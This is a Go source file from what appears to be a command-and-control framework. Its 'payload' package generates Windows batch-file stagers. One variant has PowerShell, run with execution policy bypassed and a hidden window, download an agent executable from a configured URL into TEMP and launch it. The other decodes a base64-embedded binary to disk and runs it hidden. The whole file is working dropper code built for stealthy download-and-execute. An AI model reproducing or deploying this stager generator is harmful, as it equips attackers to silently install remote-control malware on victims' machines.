package payload

import (
	"fmt"
	"strings"
)

func generateBAT(cfg Config) ([]byte, error) {
	if cfg.Embed != "" {
		return generateBATEmbedded(cfg)
	}
	args := buildAgentArgs(cfg)
	dl := cfg.Download
	template := `@echo off
powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command "$p='%%TEMP%%\burrow_stager.exe';[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;(New-Object Net.WebClient).DownloadFile('%s',$p);if (-not [String]::Equals((Get-FileHash -Algorithm SHA256 -LiteralPath $p).Hash,'%s',[System.StringComparison]::OrdinalIgnoreCase)){Remove-Item -LiteralPath $p -Force;exit 1};Start-Process $p -ArgumentList '-c','%s' -WindowStyle Hidden"
`
	return []byte(fmt.Sprintf(template, dl, cfg.DownloadSHA256, args)), nil
}

func generateBATEmbedded(cfg Config) ([]byte, error) {
	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	args := buildAgentArgs(cfg)
	template := `@echo off
powershell -ExecutionPolicy Bypass -NoProfile -NonInteractive -WindowStyle Hidden -Command "$b='B64_PLACEHOLDER';$bytes=[Convert]::FromBase64String($b);[IO.File]::WriteAllBytes($env:TEMP+'\burrow_stager.exe',$bytes);Start-Process $env:TEMP'\burrow_stager.exe' -ArgumentList '-c','AGENT_ARGS_EMBED' -WindowStyle Hidden"
`
	out := strings.ReplaceAll(template, "B64_PLACEHOLDER", b64)
	out = strings.ReplaceAll(out, "AGENT_ARGS_EMBED", args)
	return []byte(out), nil
}
